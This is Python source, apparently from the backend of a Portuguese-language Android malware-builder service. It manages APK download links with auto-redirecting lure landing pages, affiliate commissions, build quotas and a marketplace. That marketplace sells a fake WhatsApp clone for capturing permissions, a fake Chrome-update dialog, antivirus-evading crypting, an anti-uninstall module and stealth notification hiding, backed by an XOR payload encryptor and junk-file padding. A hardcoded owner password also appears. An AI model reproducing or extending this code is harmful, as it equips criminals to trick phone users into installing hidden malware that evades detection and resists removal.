        f'<img class="logo-img" src="{html_escape_lib.escape(logo_url)}" alt="Logo de {app_name}">'
        if logo_url else
        f'<div class="icon">{html_escape_lib.escape((app_name_raw[:3] or "APK").upper())}</div>'
    )

    placeholders = {
        '{{app_name}}': app_name,
        '{{title}}': title,
        '{{description}}': description,
        '{{button_text}}': button_text,
        '{{download_url}}': download_url,
        '{{logo_url}}': html_escape_lib.escape(logo_url),
        '{{logo_html}}': logo_html,
        '{{accent_color}}': html_escape_lib.escape(accent_color),
    }

    custom_html = _apk_link_safe_multiline(link.get('custom_html'), APK_LINK_HTML_MAX_LEN)
    if custom_html:
        rendered = custom_html
        for key, value in placeholders.items():
            rendered = rendered.replace(key, value)
        return rendered

    return f'''<!doctype html>
<html lang="pt-BR">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>{title}</title>
    <meta http-equiv="refresh" content="2;url={download_url}">
    <style>
        :root {{ color-scheme: dark; --accent:{accent_color}; }}
        body {{ margin:0; min-height:100vh; display:grid; place-items:center; font-family:Arial, sans-serif; background:radial-gradient(circle at top,color-mix(in srgb, var(--accent) 32%, #12365c) 0,#0a0e27 48%,#050713 100%); color:#eaf7ff; }}
        .card {{ width:min(92vw,500px); padding:32px; border:1px solid color-mix(in srgb, var(--accent) 42%, transparent); border-radius:24px; background:rgba(8,15,35,.9); box-shadow:0 24px 80px rgba(0,0,0,.45); text-align:center; }}
        .icon {{ width:82px; height:82px; border-radius:24px; display:grid; place-items:center; margin:0 auto 18px; background:linear-gradient(135deg,var(--accent),#8cc856); color:#00111a; font-size:28px; font-weight:900; letter-spacing:.02em; }}
        .logo-img {{ width:86px; height:86px; object-fit:cover; border-radius:24px; display:block; margin:0 auto 18px; box-shadow:0 12px 40px rgba(0,0,0,.35); background:#fff; }}
        h1 {{ margin:0 0 10px; font-size:1.5rem; color:#fff; }}
        p {{ color:#aab7c4; line-height:1.55; }}
        .btn {{ display:inline-flex; align-items:center; justify-content:center; min-height:48px; padding:0 22px; margin-top:12px; border-radius:14px; background:linear-gradient(135deg,var(--accent),#0099cc); color:#00111a; font-weight:800; text-decoration:none; }}
        .note {{ margin-top:18px; font-size:.82rem; color:#7f8b96; }}
    </style>
</head>
<body>
    <main class="card">
        {logo_html}
        <h1>{title}</h1>
        <p>{description}</p>
        <a class="btn" id="downloadBtn" href="{download_url}">{button_text}</a>
        <div class="note">Se nada acontecer, toque no botão acima.</div>
    </main>
    <script>setTimeout(function() {{ window.location.href = '{download_url}'; }}, 100);</script>
</body>
</html>'''


def normalize_apk_link_record(record, users):
    """Garante campos obrigatórios nos registros persistidos de links APK."""
    if not isinstance(record, dict):
        return None, True
    modified = False
    token = _apk_link_safe_text(record.get('token') or record.get('id'), 80)
    if not token:
        token = uuid.uuid4().hex
        modified = True
    if record.get('token') != token:
        record['token'] = token
        modified = True
    slug = _apk_link_safe_text(record.get('slug') or token, 80).lower()
    slug = ''.join(ch for ch in slug if ch.isalnum() or ch in ('-', '_')) or token
    if record.get('slug') != slug:
        record['slug'] = slug
        modified = True
    if not record.get('id'):
        record['id'] = token
        modified = True
    owner = _apk_link_safe_text(record.get('owner_username') or record.get('username'), 80)
    if not owner:
        return None, True
    if record.get('owner_username') != owner:
        record['owner_username'] = owner
        modified = True
    if owner in users:
        team_id = users.get(owner, {}).get('team_id')
        if record.get('team_id') != team_id:
            record['team_id'] = team_id
            modified = True
    for key, max_len in (('app_name', 120), ('original_filename', 180), ('stored_filename', 220), ('logo_filename', 220), ('landing_title', 140), ('landing_description', 600), ('button_text', 80)):
        cleaned = _apk_link_safe_text(record.get(key), max_len)
        if key == 'app_name' and not cleaned:
            cleaned = 'Aplicativo'
        if key == 'button_text' and not cleaned:
            cleaned = 'Baixar e instalar APK'
        if record.get(key, '') != cleaned:
            record[key] = cleaned
            modified = True
    accent_color = _apk_link_safe_color(record.get('accent_color'), '#00bfff')
    if record.get('accent_color') != accent_color:
        record['accent_color'] = accent_color
        modified = True
    custom_html = _apk_link_safe_multiline(record.get('custom_html'), APK_LINK_HTML_MAX_LEN)
    if record.get('custom_html', '') != custom_html:
        record['custom_html'] = custom_html
        modified = True
    try:
        size_bytes = int(record.get('size_bytes') or 0)
    except Exception:
        size_bytes = 0
    if record.get('size_bytes') != size_bytes:
        record['size_bytes'] = size_bytes
        modified = True
    try:
        download_count = int(record.get('download_count') or 0)
    except Exception:
        download_count = 0
    if record.get('download_count') != download_count:
        record['download_count'] = download_count
        modified = True
    if 'active' not in record:
        record['active'] = True
        modified = True
    if not record.get('created_at'):
        record['created_at'] = datetime.now().isoformat()
        modified = True
    if 'last_download_at' not in record:
        record['last_download_at'] = None
        modified = True
    return record, modified


def serialize_apk_link_record(record):
    """Retorna um registro APK pronto para a interface."""
    token = record.get('token')
    public_slug = get_apk_public_slug(record)
    clean_url = build_apk_clean_path(public_slug)
    public_url = build_apk_install_link(public_slug)
    return {
        'id': record.get('id') or token,
        'token': public_slug,
        'internal_token': token,
        'slug': public_slug,
        'app_name': record.get('app_name') or 'Aplicativo',
        'original_filename': record.get('original_filename') or '',
        'owner_username': record.get('owner_username') or '',
        'team_id': record.get('team_id'),
        'size_bytes': int(record.get('size_bytes') or 0),
        'download_count': int(record.get('download_count') or 0),
        'created_at': record.get('created_at'),
        'last_download_at': record.get('last_download_at'),
        'active': bool(record.get('active', True)),
        'landing_title': record.get('landing_title') or '',
        'landing_description': record.get('landing_description') or '',
        'button_text': record.get('button_text') or 'Baixar e instalar APK',
        'has_logo': bool(record.get('logo_filename')),
        'pdf_views': int(record.get('pdf_views') or 0),
        'pdf_downloads': int(record.get('pdf_downloads') or 0),
        'clean_url': clean_url,
        'copy_url': clean_url,
        'public_url': public_url,
        'open_url': clean_url,
        'download_url': f"{public_url}/download",
        'download_clean_url': f"{clean_url}/download"
    }


def get_visible_apk_links(data, username, role):
    """Filtra links APK conforme permissão do usuário logado."""
    current_user = data.get('users', {}).get(username, {})
    if role == 'owner':
        allowed_users = set(data.get('users', {}).keys())
    elif role == 'admin':
        team_id = current_user.get('team_id')
        allowed_users = {username}
        allowed_users.update(
            uname for uname, udata in data.get('users', {}).items()
            if udata.get('team_id') == team_id and udata.get('role') == 'operator'
        )
    else:
        allowed_users = {username}
    return [
        serialize_apk_link_record(link)
        for link in data.get('apk_links', [])
        if link.get('owner_username') in allowed_users
    ]


def find_apk_link(data, token):
    token = _apk_link_safe_text(token, 80).lower()
    for link in data.get('apk_links', []):
        link_slug = get_apk_public_slug(link).lower()
        link_token = _apk_link_safe_text(link.get('token'), 80).lower()
        if link_slug == token or link_token == token:
            return link
    return None


def can_manage_apk_link(data, username, role, link):
    if not link:
        return False
    if role == 'owner':
        return True
    if link.get('owner_username') == username:
        return True
    if role == 'admin':
        current_team = data.get('users', {}).get(username, {}).get('team_id')
        owner_team = data.get('users', {}).get(link.get('owner_username'), {}).get('team_id')
        return bool(current_team and current_team == owner_team)
    return False


def calculate_commission(sale_amount, commission_percent):
    sale = _safe_float(sale_amount, 0.0, minimum=0.0)
    percent = _safe_float(commission_percent, AFFILIATE_DEFAULT_COMMISSION_PERCENT, minimum=0.0, maximum=100.0)
    return round((sale * percent) / 100.0, 2)


def normalize_affiliate_record(record, users):
    """Garante campos obrigatórios em uma indicação/comissão."""
    if not isinstance(record, dict):
        return None, True
    modified = False
    if not record.get('id'):
        record['id'] = str(uuid.uuid4())
        modified = True
    operator = _affiliate_safe_text(record.get('operator_username'), 80)
    if not operator:
        operator = _affiliate_safe_text(record.get('referrer_username'), 80)
    if not operator:
        return None, True
    if record.get('operator_username') != operator:
        record['operator_username'] = operator
        modified = True
    for key, max_len in (
        ('customer_name', 120), ('customer_contact', 160), ('plan', 120), ('notes', 500),
        ('admin_notes', 500), ('referral_code', 40)
    ):
        cleaned = _affiliate_safe_text(record.get(key), max_len)
        if record.get(key, '') != cleaned:
            record[key] = cleaned
            modified = True
    sale_amount = round(_safe_float(record.get('sale_amount'), 0.0, minimum=0.0), 2)
    if record.get('sale_amount') != sale_amount:
        record['sale_amount'] = sale_amount
        modified = True
    default_percent = users.get(operator, {}).get('affiliate_commission_percent', AFFILIATE_DEFAULT_COMMISSION_PERCENT)
    percent = round(_safe_float(record.get('commission_percent'), default_percent, minimum=0.0, maximum=100.0), 2)
    if record.get('commission_percent') != percent:
        record['commission_percent'] = percent
        modified = True
    amount = calculate_commission(sale_amount, percent)
    if record.get('commission_amount') != amount:
        record['commission_amount'] = amount
        modified = True
    status = _affiliate_safe_text(record.get('status') or 'pending', 30).lower()
    if status not in AFFILIATE_STATUSES:
        status = 'pending'
    if record.get('status') != status:
        record['status'] = status
        modified = True
    if not record.get('created_at'):
        record['created_at'] = datetime.now().isoformat()
        modified = True
    return record, modified


def serialize_affiliate_record(record):
    """Prepara a indicação para retorno na API."""
    item = dict(record)
    item['status_label'] = AFFILIATE_STATUS_LABELS.get(item.get('status'), item.get('status', ''))
    return item


def get_affiliate_summary(records):
    """Calcula totais por status para o painel de indicações."""
    summary = {
        'total_referrals': len(records),
        'pending_count': 0,
        'approved_count': 0,
        'paid_count': 0,
        'cancelled_count': 0,
        'pending_commission': 0.0,
        'approved_commission': 0.0,
        'paid_commission': 0.0,
        'total_sales': 0.0,
        'total_commission': 0.0
    }
    for record in records:
        status = record.get('status', 'pending')
        amount = _safe_float(record.get('commission_amount'), 0.0, minimum=0.0)
        sale = _safe_float(record.get('sale_amount'), 0.0, minimum=0.0)
        summary['total_sales'] += sale
        summary['total_commission'] += amount
        if status == 'pending':
            summary['pending_count'] += 1
            summary['pending_commission'] += amount
        elif status == 'approved':
            summary['approved_count'] += 1
            summary['approved_commission'] += amount
        elif status == 'paid':
            summary['paid_count'] += 1
            summary['paid_commission'] += amount
        elif status == 'cancelled':
            summary['cancelled_count'] += 1
    for key in ('pending_commission', 'approved_commission', 'paid_commission', 'total_sales', 'total_commission'):
        summary[key] = round(summary[key], 2)
    return summary

def normalize_site_settings(settings):
    """Normaliza as preferências visuais do painel por usuário."""
    cfg = dict(SITE_SETTINGS_DEFAULTS)
    if isinstance(settings, dict):
        cfg.update(settings)
    color = str(cfg.get("site_color") or SITE_SETTINGS_DEFAULTS["site_color"]).strip().lower()
    if not color.startswith('#'):
        color = '#' + color
    if len(color) != 7 or any(ch not in '0123456789abcdef#' for ch in color) or color.count('#') != 1:
        color = SITE_SETTINGS_DEFAULTS["site_color"]
    cfg["site_color"] = color
    lang = str(cfg.get("site_language") or SITE_SETTINGS_DEFAULTS["site_language"]).strip()
    if lang not in SITE_LANGUAGES:
        lang = SITE_SETTINGS_DEFAULTS["site_language"]
    cfg["site_language"] = lang
    cfg["compact_mode"] = bool(cfg.get("compact_mode", False))
    return cfg

# --- GESTÃO DE DADOS COM HIERARQUIA ---
# O data.json é usado como banco de dados por rotas web e threads de build.
# Por isso, toda leitura/escrita precisa ser protegida por uma trava global e
# toda gravação precisa ser atômica para evitar que logins "sumam" após algum tempo.
DATA_LOCK = threading.RLock()
DATA_BACKUP_FILE = DATA_FILE + '.bak'
DATA_TMP_FILE = DATA_FILE + '.tmp'


def get_initial_data():
    """Retorna a estrutura mínima do banco local quando data.json ainda não existe."""
    return {
        "users": {
            "risada": {
                "password": "bypass01S",
                "role": "owner",
                "created_at": datetime.now().isoformat(),
                "expires_at": None,
                "status": "active",
                "builds": [],
                "team_id": None,
                "max_sessions": 0,
                "active_sessions": [],
                "daily_apk_limit": 0,
                "daily_apk_count": 0,
                "daily_apk_reset_date": datetime.now().strftime("%Y-%m-%d"),
                "site_settings": dict(SITE_SETTINGS_DEFAULTS),
                "affiliate_enabled": True,
                "affiliate_commission_percent": AFFILIATE_DEFAULT_COMMISSION_PERCENT,
                "referral_code": "RISADINHAXX7",
                "referred_by": None
            }
        },
        "teams": {},
        "history": [],
        "chat_messages": [],
        "chat_groups": {},
        "referrals": [],
        "access_orders": [],
        "apk_links": [],
        "affiliate_settings": {
            "default_commission_percent": AFFILIATE_DEFAULT_COMMISSION_PERCENT
        },
        "reseller_subscriptions": [],
        "reseller_credentials": []
    }


DEFAULT_MARKETPLACE_PRODUCTS = [
    {
        "id": "bypass_wa_clone",
        "name": "Clone WhatsApp Bypass",
        "description": "Template ultra realista de clone do WhatsApp para capturar permissões com maior taxa de sucesso.",
        "price": 120.00,
        "icon": "fab fa-whatsapp",
        "category": "Templates"
    },
    {
        "id": "bypass_chrome_update",
        "name": "Chrome Update FUD",
        "description": "Diálogo FUD de atualização do Chrome nativo do Android. Altíssima conversão de instalações.",
        "price": 150.00,
        "icon": "fab fa-chrome",
        "category": "Templates"
    },
    {
        "id": "service_crypt_vip",
        "name": "Serviço Crypt VIP (Mensal)",
        "description": "Ofuscação de código e recursos nativa para evitar detecções de antivírus comuns (Play Protect, Avast, Kaspersky).",
        "price": 250.00,
        "icon": "fas fa-shield-alt",
        "category": "Serviços"
    },
    {
        "id": "addon_anti_uninstall",
        "name": "Módulo Anti-Desinstalação",
        "description": "Injeta um mecanismo de auto-defesa no APK que dificulta e impede a remoção do aplicativo pelo usuário comum.",
        "price": 180.00,
        "icon": "fas fa-lock",
        "category": "Módulos"
    },
    {
        "id": "addon_stealth_notifications",
        "name": "Ocultação de Notificações VIP",
        "description": "Permite que o aplicativo execute tarefas em background e silencie notificações do sistema de maneira furtiva.",
        "price": 90.00,
        "icon": "fas fa-eye-slash",
        "category": "Módulos"
    },
    {
        "id": "support_priority",
        "name": "Suporte Prioritário 24/7",
        "description": "Acesso direto à equipe de desenvolvedores para ajuda personalizada em suas campanhas e builds.",
        "price": 60.00,
        "icon": "fas fa-headset",
        "category": "Outros"
    }
]

def load_marketplace_products(db):
    if "marketplace_products" not in db or not isinstance(db.get("marketplace_products"), list) or len(db.get("marketplace_products")) == 0:
        db["marketplace_products"] = list(DEFAULT_MARKETPLACE_PRODUCTS)
    return db["marketplace_products"]


def normalize_data_schema(data):
    """Garante campos obrigatórios sem alterar senhas, cargos ou usuários existentes."""
    if not isinstance(data, dict):
        data = {}
    modified = False

    if "users" not in data or not isinstance(data.get("users"), dict):
        data["users"] = {}
        modified = True
    if "teams" not in data or not isinstance(data.get("teams"), dict):
        data["teams"] = {}
        modified = True
    if "history" not in data or not isinstance(data.get("history"), list):
        data["history"] = []
        modified = True
    if "chat_messages" not in data or not isinstance(data.get("chat_messages"), list):
        data["chat_messages"] = []
        modified = True
    if "chat_groups" not in data or not isinstance(data.get("chat_groups"), dict):
        data["chat_groups"] = {}
        modified = True
    if "referrals" not in data or not isinstance(data.get("referrals"), list):
        data["referrals"] = []
        modified = True
    if "access_orders" not in data or not isinstance(data.get("access_orders"), list):
        data["access_orders"] = []
        modified = True
    if "apk_links" not in data or not isinstance(data.get("apk_links"), list):
        data["apk_links"] = []
        modified = True
    if "affiliate_settings" not in data or not isinstance(data.get("affiliate_settings"), dict):
        data["affiliate_settings"] = {"default_commission_percent": AFFILIATE_DEFAULT_COMMISSION_PERCENT}
        modified = True
    default_percent = _safe_float(data["affiliate_settings"].get("default_commission_percent"), AFFILIATE_DEFAULT_COMMISSION_PERCENT, minimum=0.0, maximum=100.0)
    if data["affiliate_settings"].get("default_commission_percent") != default_percent:
        data["affiliate_settings"]["default_commission_percent"] = default_percent
        modified = True

    if "server_status" not in data:
        data["server_status"] = "operational"
        modified = True

    if "withdrawals" not in data or not isinstance(data.get("withdrawals"), list):
        data["withdrawals"] = []
        modified = True

    if "trial_ips" not in data or not isinstance(data.get("trial_ips"), list):
        data["trial_ips"] = []
        modified = True

    if "trial_device_ids" not in data or not isinstance(data.get("trial_device_ids"), list):
        data["trial_device_ids"] = []
        modified = True

    if "trial_telegram_chat_ids" not in data or not isinstance(data.get("trial_telegram_chat_ids"), list):
        data["trial_telegram_chat_ids"] = []
        modified = True

    if "trial_ips" not in data or not isinstance(data.get("trial_ips"), list):
        data["trial_ips"] = []
        modified = True

    if "trial_device_ids" not in data or not isinstance(data.get("trial_device_ids"), list):
        data["trial_device_ids"] = []
        modified = True

    if "trial_telegram_chat_ids" not in data or not isinstance(data.get("trial_telegram_chat_ids"), list):
        data["trial_telegram_chat_ids"] = []
        modified = True

    if "tutorials" not in data or not isinstance(data.get("tutorials"), list):
        data["tutorials"] = []
        modified = True

    if "marketplace_orders" not in data or not isinstance(data.get("marketplace_orders"), list):
        data["marketplace_orders"] = []
        modified = True

    if "marketplace_products" not in data or not isinstance(data.get("marketplace_products"), list) or len(data.get("marketplace_products")) == 0:
        data["marketplace_products"] = list(DEFAULT_MARKETPLACE_PRODUCTS)
        modified = True

    if "reseller_subscriptions" not in data or not isinstance(data.get("reseller_subscriptions"), list):
        data["reseller_subscriptions"] = []
        modified = True

    if "reseller_credentials" not in data or not isinstance(data.get("reseller_credentials"), list):
        data["reseller_credentials"] = []
        modified = True

    used_referral_codes = set()

    for uname, udata in list(data["users"].items()):
        if not isinstance(udata, dict):
            data["users"][uname] = {}
            udata = data["users"][uname]
            modified = True
        if "max_sessions" not in udata:
            udata["max_sessions"] = 0
            modified = True
        if "active_sessions" not in udata or not isinstance(udata.get("active_sessions"), list):
            udata["active_sessions"] = []
            modified = True
        if "daily_apk_limit" not in udata:
            udata["daily_apk_limit"] = 0
            modified = True
        if "daily_apk_count" not in udata:
            udata["daily_apk_count"] = 0
            modified = True
        if "daily_apk_reset_date" not in udata:
            udata["daily_apk_reset_date"] = datetime.now().strftime("%Y-%m-%d")
            modified = True
        if "unlocked_addons" not in udata or not isinstance(udata.get("unlocked_addons"), list):
            udata["unlocked_addons"] = []
            modified = True
        normalized_settings = normalize_site_settings(udata.get("site_settings"))
        if udata.get("site_settings") != normalized_settings:
            udata["site_settings"] = normalized_settings
            modified = True
        if "affiliate_enabled" not in udata:
            udata["affiliate_enabled"] = True
            modified = True
        commission_percent = round(_safe_float(udata.get("affiliate_commission_percent"), default_percent, minimum=0.0, maximum=100.0), 2)
        if udata.get("affiliate_commission_percent") != commission_percent:
            udata["affiliate_commission_percent"] = commission_percent
            modified = True
        current_code = _safe_text(udata.get("referral_code"), "", 40).upper()
        if not current_code or current_code in used_referral_codes:
            current_code = generate_referral_code(uname, used_referral_codes)
            modified = True
        if udata.get("referral_code") != current_code:
            udata["referral_code"] = current_code
            modified = True
        used_referral_codes.add(current_code)
        if "referred_by" not in udata:
            udata["referred_by"] = None
            modified = True

    normalized_referrals = []
    for referral in data.get("referrals", []):
        normalized, changed = normalize_affiliate_record(referral, data["users"])
        if normalized:
            normalized_referrals.append(normalized)
        if changed:
            modified = True
    if data.get("referrals") != normalized_referrals:
        data["referrals"] = normalized_referrals
        modified = True

    normalized_access_orders = []
    seen_access_order_ids = set()
    for access_order in data.get("access_orders", []):
        normalized, changed = normalize_access_order_record(access_order, data["users"])
        if normalized and normalized.get("id") not in seen_access_order_ids:
            seen_access_order_ids.add(normalized.get("id"))
            normalized_access_orders.append(normalized)
        else:
            changed = True
        if changed:
            modified = True
    if data.get("access_orders") != normalized_access_orders:
        data["access_orders"] = normalized_access_orders
        modified = True

    normalized_apk_links = []
    seen_apk_tokens = set()
    for apk_link in data.get("apk_links", []):
        normalized, changed = normalize_apk_link_record(apk_link, data["users"])
        if normalized and normalized.get("token") not in seen_apk_tokens:
            seen_apk_tokens.add(normalized.get("token"))
            normalized_apk_links.append(normalized)
        else:
            changed = True
        if changed:
            modified = True
    if data.get("apk_links") != normalized_apk_links:
        data["apk_links"] = normalized_apk_links
        modified = True

    return data, modified


def _read_json_file(path):
    with open(path, 'r', encoding='utf-8') as f:
        return json.load(f)


def _atomic_write_json(path, data):
    """Grava JSON de forma ultra-rápida e atômica."""
    import time
    os.makedirs(os.path.dirname(path), exist_ok=True)
    tmp_path = path + f'.{os.getpid()}.{threading.get_ident()}.tmp'
    try:
        with open(tmp_path, 'w', encoding='utf-8') as f:
            json.dump(data, f, separators=(',', ':'), ensure_ascii=False)
    except Exception as write_err:
        print(f"[Error writing JSON temp file] {write_err}")
        if os.path.exists(tmp_path):
            try: os.remove(tmp_path)
            except: pass
        raise write_err

    # Renomeia com retentativas para evitar conflito de acesso (comum no Windows)
    for i in range(5):
        try:
            if os.path.exists(path):
                try: os.remove(path)
                except: pass
            os.replace(tmp_path, path)
            return
        except Exception as rename_err:
            if i == 4:
                # Se falhar após 5 tentativas, escreve diretamente no caminho original como fallback
                print(f"[Warning] Renaming tmp to {path} failed: {rename_err}. Writing directly.")
                try:
                    with open(path, 'w', encoding='utf-8') as f:
                        json.dump(data, f, indent=4, ensure_ascii=False)
                        f.write('\n')
                except Exception as direct_err:
                    print(f"[Critical Error] Direct write to {path} failed: {direct_err}")
                try: os.remove(tmp_path)
                except: pass
            else:
                time.sleep(0.1)


def load_data():
    """Carrega data.json com proteção contra concorrência e recuperação por backup."""
    with DATA_LOCK:
        os.makedirs(os.path.dirname(DATA_FILE), exist_ok=True)

        if not os.path.exists(DATA_FILE):
            initial_data = get_initial_data()
            _atomic_write_json(DATA_FILE, initial_data)
            _atomic_write_json(DATA_BACKUP_FILE, initial_data)
            return initial_data

        try:
            data = _read_json_file(DATA_FILE)
        except Exception as e:
            print(f"Erro ao carregar data.json: {e}")
            try:
                data = _read_json_file(DATA_BACKUP_FILE)
                print("data.json recuperado a partir do backup íntegro.")
                _atomic_write_json(DATA_FILE, data)
            except Exception as backup_error:
                print(f"Erro ao carregar backup do data.json: {backup_error}")
                # Evita retornar usuários vazios silenciosamente, que causava 'Login incorreto'
                # sem explicar o problema real no console.
                data = get_initial_data()
                _atomic_write_json(DATA_FILE, data)
                _atomic_write_json(DATA_BACKUP_FILE, data)

        data, modified = normalize_data_schema(data)
        if modified:
            _atomic_write_json(DATA_FILE, data)
        # Backup atualizado
        _atomic_write_json(DATA_BACKUP_FILE, data)
        return data


def get_telegram_bot_token():
    token = os.environ.get('TELEGRAM_BOT_TOKEN')
    if token:
        return token
    try:
        db = load_data()
        token = db.get("telegram_bot_token")
        if token:
            return token
    except:
        pass
    return None


def get_telegram_chat_id():
    chat_id = os.environ.get('TELEGRAM_CHAT_ID')
    if chat_id:
        return chat_id
    try:
        db = load_data()
        chat_id = db.get("telegram_chat_id")
        if chat_id:
            return chat_id
    except:
        pass
    return None


def save_data(data):
    """Salva data.json de forma atômica e ultra-rápida."""
    with DATA_LOCK:
        data, _ = normalize_data_schema(data)
        _atomic_write_json(DATA_FILE, data)

def is_user_expired(user_data):
    if user_data.get('status') == 'inactive': return True
    expires_at = user_data.get('expires_at')
    if expires_at:
        try:
            exp_date = datetime.fromisoformat(expires_at)
            if datetime.now() > exp_date: return True
        except: pass
    return False

def is_user_vip(user_data):
    if not isinstance(user_data, dict):
        return False
    # Donos e administradores são considerados VIP automaticamente
    if user_data.get('role') in ('owner', 'admin'):
        return True
    # Se tiver um flag explícito de is_vip
    if user_data.get('is_vip'):
        return True
    # Se tiver o addon do crypt VIP ou ocultação de notificações VIP
    unlocked = user_data.get('unlocked_addons', [])
    if 'service_crypt_vip' in unlocked or 'addon_stealth_notifications' in unlocked:
        return True
    return False

def get_user_role(username):
    data = load_data()
    if username in data["users"]:
        return data["users"][username].get("role", "operator")
    return None

def get_team_id(username):
    data = load_data()
    if username in data["users"]:
        return data["users"][username].get("team_id")
    return None

def can_manage_user(current_user, target_user):
    """Verifica se current_user pode gerenciar target_user"""
    data = load_data()
    current_role = data["users"].get(current_user, {}).get("role")
    target_role = data["users"].get(target_user, {}).get("role")
    
    if current_role == "owner": return True  # Owner pode gerenciar todos
    if current_role == "admin":
        # Admin pode gerenciar qualquer operador no sistema
        if target_role == "operator":
            return True
    return False

def add_history(user, action, details):
    data = load_data()
    data["history"].insert(0, {"user": user, "action": action, "details": details, "timestamp": datetime.now().strftime("%d/%m/%Y %H:%M:%S")})
    data["history"] = data["history"][:500]
    save_data(data)

def add_build_history(username, app_name, status, build_id, output_file=None):
    data = load_data()
    if username in data["users"]:
        if "builds" not in data["users"][username]: data["users"][username]["builds"] = []
        build_record = {
            "build_id": build_id,
            "username": username,
            "app_name": app_name,
            "status": status,
            "timestamp": datetime.now().isoformat(),
            "date_display": datetime.now().strftime("%d/%m/%Y %H:%M:%S")
        }
        if output_file:
            build_record["output_file"] = output_file
        data["users"][username]["builds"].insert(0, build_record)
        data["users"][username]["builds"] = data["users"][username]["builds"][:500]
        save_data(data)

def consolidate_builds(builds):
    """Consolida eventos do mesmo build_id mantendo o estado mais recente para exibição no Dashboard."""
    consolidated = {}
    status_priority = {"erro": 3, "concluido": 2, "processando": 1}
    for build in builds:
        if not isinstance(build, dict):
            continue
        build_id = build.get("build_id")
        if not build_id:
            continue
        current = consolidated.get(build_id)
        if current is None:
            consolidated[build_id] = dict(build)
            continue
        build_time = build.get("timestamp", "")
        current_time = current.get("timestamp", "")
        build_priority = status_priority.get(build.get("status"), 0)
        current_priority = status_priority.get(current.get("status"), 0)
        if build_time >= current_time or build_priority > current_priority:
            merged = dict(current)
            merged.update(build)
            if current.get("output_file") and not merged.get("output_file"):
                merged["output_file"] = current.get("output_file")
            consolidated[build_id] = merged
    return sorted(consolidated.values(), key=lambda b: b.get("timestamp", ""), reverse=True)

# --- CONTROLE DE SESSÕES SIMULTÂNEAS ---
def register_session(username, session_token):
    """Registra uma nova sessão ativa para o usuário."""
    try:
        with DATA_LOCK:
            db = load_data()
            if username in db["users"]:
                sessions = db["users"][username].get("active_sessions", [])
                # Evita duplicidade do mesmo token caso o navegador repita a requisição.
                sessions = [s for s in sessions if s.get("token") != session_token]
                sessions.append({
                    "token": session_token,
                    "created_at": datetime.now().isoformat(),
                    "last_seen": datetime.now().isoformat()
                })
                db["users"][username]["active_sessions"] = sessions
                save_data(db)
    except Exception as e:
        print(f"Erro ao registrar sessão: {e}")


def remove_session(username, session_token):
    """Remove uma sessão ativa do usuário."""
    with DATA_LOCK:
        db = load_data()
        if username in db["users"]:
            sessions = db["users"][username].get("active_sessions", [])
            db["users"][username]["active_sessions"] = [s for s in sessions if s.get("token") != session_token]
            save_data(db)


def update_session_heartbeat(username, session_token, min_interval_seconds=30):
    """Atualiza o last_seen da sessão ativa sem gravar no disco a cada requisição."""
    with DATA_LOCK:
        db = load_data()
        if username in db["users"]:
            sessions = db["users"][username].get("active_sessions", [])
            now = datetime.now()
            changed = False
            for s in sessions:
                if s.get("token") == session_token:
                    try:
                        last_seen = datetime.fromisoformat(s.get("last_seen", s.get("created_at", "")))
                    except Exception:
                        last_seen = datetime.min
                    if (now - last_seen).total_seconds() >= min_interval_seconds:
                        s["last_seen"] = now.isoformat()
                        changed = True
                    break
            if changed:
                db["users"][username]["active_sessions"] = sessions
                save_data(db)


def cleanup_stale_sessions(username, timeout_minutes=60):
    """Remove sessões inativas há mais de timeout_minutes minutos."""
    with DATA_LOCK:
        db = load_data()
        if username not in db["users"]:
            return
        sessions = db["users"][username].get("active_sessions", [])
        cutoff = datetime.now() - timedelta(minutes=timeout_minutes)
        active = []
        for s in sessions:
            try:
                last_seen = datetime.fromisoformat(s.get("last_seen", s.get("created_at", "")))
                if last_seen > cutoff:
                    active.append(s)
            except Exception:
                pass
        if len(active) != len(sessions):
            db["users"][username]["active_sessions"] = active
            save_data(db)


def check_session_limit(username):
    """
    Verifica se o usuário pode iniciar uma nova sessão.
    Retorna (pode_logar: bool, sessoes_ativas: int, limite: int)
    """
    with DATA_LOCK:
        # Primeiro limpa sessões expiradas.
        cleanup_stale_sessions(username)
        db = load_data()
        if username not in db["users"]:
            return False, 0, 0
        user = db["users"][username]
        max_sessions = user.get("max_sessions", 0)
        active_sessions = user.get("active_sessions", [])
        count = len(active_sessions)
        # 0 = sem limite.
        if max_sessions == 0:
            return True, count, 0
        return count < max_sessions, count, max_sessions

def check_daily_apk_limit(username):
    """
    Verifica se o usuário pode gerar um novo APK hoje.
    Reseta o contador se a data mudou.
    Retorna (pode_gerar: bool, apks_hoje: int, limite: int)
    """
    with DATA_LOCK:
        db = load_data()
        if username not in db["users"]:
            return False, 0, 0
        user = db["users"][username]
        daily_limit = user.get("daily_apk_limit", 0)
        daily_count = user.get("daily_apk_count", 0)
        reset_date = user.get("daily_apk_reset_date", datetime.now().strftime("%Y-%m-%d"))
        today = datetime.now().strftime("%Y-%m-%d")
        
        # Se a data mudou, reseta o contador
        if reset_date != today:
            user["daily_apk_count"] = 0
            user["daily_apk_reset_date"] = today
            save_data(db)
            daily_count = 0
        
        # 0 = sem limite
        if daily_limit == 0:
            return True, daily_count, 0
        return daily_count < daily_limit, daily_count, daily_limit

def increment_daily_apk_count(username):
    """
    Incrementa o contador diário de APKs do usuário.
    """
    with DATA_LOCK:
        db = load_data()
        if username in db["users"]:
            today = datetime.now().strftime("%Y-%m-%d")
            reset_date = db["users"][username].get("daily_apk_reset_date", today)
            
            # Se a data mudou, reseta o contador
            if reset_date != today:
                db["users"][username]["daily_apk_count"] = 0
                db["users"][username]["daily_apk_reset_date"] = today
            
            db["users"][username]["daily_apk_count"] = db["users"][username].get("daily_apk_count", 0) + 1
            save_data(db)



def encrypt_lcg(data, seed):
    j = seed
    encrypted = bytearray()
    for byte in data:
        j = ((j * 1664525) + 1013904223) & 0xFFFFFFFF
        xor_val = (j >> 24) & 0xFF
        encrypted.append(byte ^ xor_val)
    return encrypted

def generate_junk_file(file_path, target_size_bytes, header=b''):
    chunk_size = 1024 * 1024
    written = len(header)
    with open(file_path, 'wb') as f:
        if header:
            f.write(header)
        while written < target_size_bytes:
            to_write = min(chunk_size, target_size_bytes - written)
            f.write(os.urandom(to_write))
            written += to_write

# --- EDITOR VISUAL DO APK: valida e aplica no build somente valores seguros vindos do formulário web. ---
APK_INTERFACE_DEFAULTS = {
    "language": "pt-BR",
    "subtitle": "Preparando ambiente seguro...",
    "status_title": "Instalação em andamento",
